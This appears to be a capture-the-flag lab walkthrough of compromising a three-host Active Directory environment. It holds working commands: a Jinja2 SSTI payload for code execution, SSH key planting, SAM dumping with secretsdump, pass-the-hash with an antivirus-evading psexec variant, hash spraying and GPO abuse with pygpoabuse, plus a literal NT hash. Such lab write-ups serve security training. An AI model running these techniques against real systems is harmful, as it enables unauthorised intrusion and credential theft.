# Odyssey
*lab link:* https://www.hacksmarter.org/courses/1205dc56-4441-47f0-b7d0-47b2113c43dc/take
# Port enumeration
## Web-01
### rustscan
```bash
rustscan -a 10.0.17.74 -g -- -Pn
10.0.17.74 -> [22,5000]
```

### nmap
```bash
sudo nmap -sTCV -Pn -open -T4 10.0.17.74 -p 22,5000

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 69:9e:be:d5:bb:29:11:77:c3:5e:a1:1c:94:3a:12:bf (ECDSA)
|_  256 27:a3:d4:e6:fc:3b:d3:ac:10:17:3e:be:88:2d:06:b7 (ED25519)
5000/tcp open  http    Werkzeug httpd 3.1.3 (Python 3.12.3)
|_http-title: Odyssey Portal
|_http-server-header: Werkzeug/3.1.3 Python/3.12.3
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

We can conclude that this server has an open SSH port and a python web service running on port 5000. 

## WKST-01
```bash
rustscan -a 10.0.24.186 -g -- -Pn                                        
10.0.24.186 -> [135,139,445,3389,49668,49670]
```

### nmap
```bash
└─$ sudo nmap -sTCV -Pn -open -T4 10.0.24.186 -p 135,139,445,3389,49668,49670

PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server
| ssl-cert: Subject: commonName=EC2AMAZ-NS87CNK.hsm.local
| Not valid before: 2026-10-18T00:55:16
|_Not valid after:  2027-04-19T00:55:16
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info: 
|   Target_Name: HSM
|   NetBIOS_Domain_Name: HSM
|   NetBIOS_Computer_Name: EC2AMAZ-NS87CNK
|   DNS_Domain_Name: hsm.local
|   DNS_Computer_Name: EC2AMAZ-NS87CNK.hsm.local
|   Product_Version: 10.0.26100
|_  System_Time: 2026-10-20T02:39:35+00:00
49668/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  msrpc         Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.991%I=7%D=10/19%Time=6AD6D43C%P=x86_64-pc-linux-gnu%r(
SF:TerminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x0
SF:2\0\0\0");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-10-20T02:39:36
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 75.70 seconds

```

note: Domain joined Windows machine with multiple open ports as RDP, RPC, SMB...
## DC-01
```bash
rustscan -a 10.0.28.113 -g -- -Pn                          
10.0.28.113 -> [53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389]
```

### nmap
```bash
└─$ sudo nmap -sTCV -Pn -open -T4 10.0.28.113 -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389

PORT     STATE SERVICE           VERSION
53/tcp   open  domain            Simple DNS Plus
88/tcp   open  kerberos-sec      Microsoft Windows Kerberos (server time: 2026-10-22 00:17:52Z)
135/tcp  open  msrpc             Microsoft Windows RPC
139/tcp  open  netbios-ssn       Microsoft Windows netbios-ssn
389/tcp  open  ldap              Microsoft Windows Active Directory LDAP (Domain: hsm.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ldapssl?
3268/tcp open  ldap              Microsoft Windows Active Directory LDAP (Domain: hsm.local, Site: Default-First-Site-Name)
3269/tcp open  globalcatLDAPssl?
3389/tcp open  ms-wbt-server
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hsm.local
| Not valid before: 2026-10-18T00:55:29
|_Not valid after:  2027-04-19T00:55:29
| rdp-ntlm-info: 
|   Target_Name: HSM
|   NetBIOS_Domain_Name: HSM
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hsm.local
|   DNS_Computer_Name: DC01.hsm.local
|   Product_Version: 10.0.26100
|_  System_Time: 2026-10-22T00:18:05+00:00
5985/tcp open  http              Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp open  mc-nmf            .NET Message Framing
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.991%I=7%D=10/21%Time=6AD95635%P=x86_64-pc-linux-gnu%r(
SF:TerminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x0
SF:2\0\0\0");
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-10-22T00:18:06
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 40.64 seconds

```

notes: Windows machine. Kerberos, LDAP, Kerboeros and DNS ports indicate this is a domain controller.

---
# Web-01
## Web service discovery

### Web paths enumeration

Using "feroxbuster", we can discovers some paths

![[Pasted image 20261018212058.png]]

"/login" path seam interesting.

We can see an SQL error message

![[Pasted image 20261018212614.png]]
Since I discovered an other attack path, I wont be trying "SQLi" on this machine. Still, in a real engagement it is a good finding. 
### SSTI
Since web server is running on Python, lets try "SSTI" by doing the math test on the rendering function.

![[Pasted image 20261018213418.png]]

And we can conclude that it's vulnerable.
![[Pasted image 20261018213455.png]]

Result also confirm that it using the "Jinja2" template. which can help us to chose the proper payload.

to execute "id", this is the right payload:
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

![[Pasted image 20261018215301.png]]

And now we have RC on web server.
### SSH key

We found our selfs on "ghill_sa" user's home directory.
![[Pasted image 20261018223526.png]]

And were we can find his SSH private key.
![[Pasted image 20261018223418.png]]


After many tries, I wasn't able to use the found key to connect through SSH. 
But since we have remote access on this machine, we will right our own local public "id25519" public SSH key into "authorized_keys" file in "ghill_sa" directory. 
![[Pasted image 20261018231847.png]]

This will grant us the possibility to SSH to target machine without the users key.
![[Pasted image 20261019203221.png]]

## Machine Enumeration

### file enumeration

We can see now the SSH private key with the right format (since I failed to find the right one with RC). But I still can used it.
![[Pasted image 20261019211610.png]]

History file contains some of the user activity in his SSH folder but no sensitive information.

![[Pasted image 20261019211748.png]]

### User enumeration

No other user could be found other that "root" and "ubuntu".
![[Pasted image 20261019203948.png]]

### Processes analyse

We can see some or cronjobs running by root, python web service and what seams interesting is a startup script running with comprised user.
![[Pasted image 20261019204455.png]]

It looks like it serves only to start the web service.
![[Pasted image 20261019204614.png]]
![[Pasted image 20261019204602.png]]

### Privileged access

After doing all enumerating and getting a bit lost in so many rabbit holes, I had to step back to found the answers was shown from the beginning: "ghill_sa" actions in his SSH folder. So, maybe the key we found is not his?
I did tried on the other two users and it was simply "root" user key.
![[Pasted image 20261019212602.png]]

And we can find the flag in user.txt file
![[Pasted image 20261019212531.png]]

### Post exploitation

now this machine is PAWN3D, let enumerate it more to find a lateral movement path.

"Crontab" have an interesting line:
**![[Pasted image 20261019223643.png]]**

And in `/etc/update.conf` file we can find "ghill_sa" password. lets assume this is for his domain user account since the file is pushed to DC share.

![[Pasted image 20261021210318.png]]

The next step is try it with "netexec".
![[Pasted image 20261021210456.png]]

And we can see that an RDP session is possible as a local  user.

---
# WKST-01

## RDP connection

I did get some trouble, worth mentioning, to connect using "xfreerdp3" even that it worked straight away with "Remmina"'. But since I was curious why it wont connect, I did some research and found out that with new version of my favorite RDP tool, I need to add the flag `/auth-pkg-list:'!kerberos,!u2u'` in order the force an NTLM authentication instead of Kerberos.

```bash
xfreerdp3 /u:ghill_sa /p:'<password>' /v:10.0.24.186 /auth-pkg-list:'!kerberos,!u2u'
```

## Machine enumeration

Running eleveted shell was possible using the same credential but not giving us full system privilege:
![[Pasted image 20261021211604.png]]

![[Pasted image 20261021211801.png]]

But, we have the one that could do the job.

## abusing SeBackupPrivilege
This privilege will allow us to get a copy of local SAM.

So first we need to create a copy of SAM and SYSTEM files.
```powershell
reg save HKLM\SAM <path>\SAM.save reg save HKLM\SYSTEM <path>\SYSTEM
```
![[Pasted image 20261021213001.png]]

And then we can try to dump it secrets locally using "Impacket-secretsdump".
```bash
impacket-secretsdump -sam SAM -system SYSTEM local
```
![[Pasted image 20261021222210.png]]

## Privilege escalation

We did dump local Administrator hash previously.

In order to to get a privileged remote session, we can use "impacket-psexec" but it seams to be failing since AV in partially enabled on workstation.
![[Pasted image 20261023215337.png]]

We can alternatively use this:
https://github.com/sensepost/susinternals 
It is capable to bypass the AV.SusInternals works by renaming binaries to signed Microsoft names (living-off-the-land masquerade)
```bash
python3 ~/tools/win_vic/psexecsvc.py  Administrator@10.0.24.186 -hashes :<NT> -system
```

We have a stable reverse shell as system and second flag is ours.
![[Pasted image 20261023215709.png]]
![[Pasted image 20261023220016.png]]

---
# DC01

From dumped SAM files, we create lists of users and hashes.

Then we can find out a valid hash with its user on the DC using "netexec"
```bash
netexec rdp hosts.txt -u users.txt -H hashes.txt --continue-on-success
```

We can confirm that one hash is valid with the user 'bbarkinson'
![[Pasted image 20261021223844.png]]

![[Pasted image 20261021223900.png]]

We can connect using "evil-winrm".
![[Pasted image 20261021225210.png]]

## Machine enumration

We list domain user on this machine. 
![[Pasted image 20261021225400.png]]

After manual enumarating the DC and failing to use any tool because of the AV nothing was found.

## bloodhound

I did take a step back to get "bloodhoud" files and the only tool that did work was "bloodyAd"

```bash
bloodyad --host 10.0.28.113 -d hsm.local -u bbarkinson -p ':53c3709ae3d9f4428a230db81361ffbc' get bloodhound
```

![[Pasted image 20261023230200.png]]

We discover that compromised user had an outbound control over a policy.
![[Pasted image 20261023230311.png]]


Analyzing compromise path:  "bbarkinsom" user's "GenericWrite" on "Finance Policy" GPO that is linked to domain controller "OU".  this means that by injecting a command in this GPO we could add any access to users.
![[Pasted image 20261024220639.png]]

## Abusing PGO

In order to create a new users that is member to local administrators group we could use this tool:
https://github.com/Hackndo/pyGPOAbuse

pretty straightforward steps:

	1- injecting malicious task:

```bash
python3 pygpoabuse.py hsm.local/bbarkinson -hashes ':53c3709ae3d9f4428a230db81361ffbc' -gpo-id "526cdf3a-10b6-4b00-bcfa-36e59dcd71a2" -f
```
![[Pasted image 20261024221650.png]]
	
	2- back on "evil-winrm" session with  "bbarkinson", we update the GPO using command `pgupdate -force`
	
![[Pasted image 20261024221740.png]]

We can then verify if the new local admin is created on same remote session.
![[Pasted image 20261024221852.png]]

## Privilege escalation

We can use the same tools that we used on the workstation:
![[Pasted image 20261024222018.png]]

And DC is compomised.

---
Happy hunting !

